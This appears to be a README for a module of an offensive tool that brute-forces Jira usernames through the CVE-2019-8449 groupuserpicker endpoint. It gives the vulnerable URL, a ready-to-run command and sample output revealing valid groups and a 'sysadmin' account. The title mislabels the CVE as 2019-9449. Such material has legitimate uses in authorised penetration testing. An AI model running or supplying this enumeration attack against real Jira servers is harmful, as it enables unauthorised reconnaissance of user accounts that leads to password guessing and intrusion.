# CVE-2019-9449 Brute Force 

This threaded module guesses usernames against the url below via CVE-2019-8449

module name: `cve_2019_8449_brute`

url: `rest/api/latest/groupuserpicker?query={username}&maxResults=50000&showAvatar=true`

```
python3 j-pwn.py --single http://JIRASRVER --module cve_2019_8449_brute --dict ../jira.users.txt
     
[INFO] Running module cve_2019_8449_brute with dictionary ../jira.users.txt
INFO: Total usernames to check: 43
INFO: Groups matching 'developers':
    - Group Name: developers
INFO: Groups matching 'users':
    - Group Name: users
+ Valid username found: sysadmin
    - HTML: System Administrator (<strong>sysadmin</strong>)
    - Display Name: System Administrator

+ Vulnerabilities Found:
+ [CVE-2019-8449 | Username Enumeration] Valid Group Name found: developers
+ [CVE-2019-8449 | Username Enumeration] Valid Group Name found: users
+ [CVE-2019-8449 | Username Enumeration] Valid username found: sysadmin
```

Notes:

The module prints some status so you can see what's happening
You can set verbose = True in the module code if you want to see each request being made